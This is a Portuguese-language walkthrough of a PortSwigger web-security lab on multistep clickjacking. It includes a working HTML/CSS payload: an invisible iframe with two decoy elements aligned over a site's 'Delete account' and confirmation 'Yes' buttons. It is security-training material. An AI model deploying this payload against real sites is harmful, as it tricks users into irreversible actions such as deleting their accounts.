# Lab 05 — Multistep Clickjacking

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/clickjacking/lab-multistep
**Categoria:** Clickjacking

## Objetivo

Enganar a vítima em dois cliques consecutivos para deletar a conta: clicar em "Delete account" e depois confirmar no modal com "Yes".

## Vulnerabilidade

A exclusão da conta requer dois cliques: clicar em "Delete account" e confirmar na dialog de confirmação ("Yes"). O exploit usa múltiplos elementos de decoy posicionados sequencialmente para capturar ambos os cliques. A proteção por confirmação modal não impede clickjacking — o atacante simplesmente prepara dois decoys.

## Passos para resolver

1. Mapear a sequência de cliques necessária para deletar conta (botão + confirmação)
2. Calibrar posição do `#decoy1` sobre "Delete account" (usar `opacity: 0.5`)
3. Após o primeiro clique, o modal de confirmação aparece — calibrar `#decoy2` sobre "Yes"
4. Testar com `opacity: 0.5` para calibrar e `opacity: 0.0001` para entregar à vítima

## Exploit / Payload

```html
<style>
  iframe {
    position: relative;
    width: 500px;
    height: 700px;
    opacity: 0.0001;
    z-index: 2;
  }
  /* Primeiro decoy: "Click me first" alinhado com botão "Delete account" */
  #decoy1 {
    position: absolute;
    top: 330px;
    left: 50px;
    z-index: 1;
    font-size: 20px;
    font-weight: bold;
    color: blue;
  }
  /* Segundo decoy: "Click me next" alinhado com botão de confirmação */
  #decoy2 {
    position: absolute;
    top: 285px;
    left: 200px;
    z-index: 1;
    font-size: 20px;
    font-weight: bold;
    color: red;
  }
</style>

<div id="decoy1">Click me first</div>
<div id="decoy2">Click me next</div>
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account"></iframe>
```

## Por que funciona

Ações que requerem confirmação modal adicionam apenas uma etapa ao fluxo, não uma barreira intransponível para clickjacking. O atacante simplesmente posiciona dois elementos de decoy: o primeiro alinhado ao botão "Delete account" e o segundo alinhado ao botão "Yes" do modal de confirmação. Após o primeiro clique no iframe invisível, o estado da página muda e o modal aparece na mesma posição onde o segundo decoy está posicionado. A vítima, seguindo as instruções do site malicioso ("Click me first", "Click me next"), executa os dois cliques necessários para completar a exclusão da conta sem perceber que está interagindo com um iframe sobreposto.
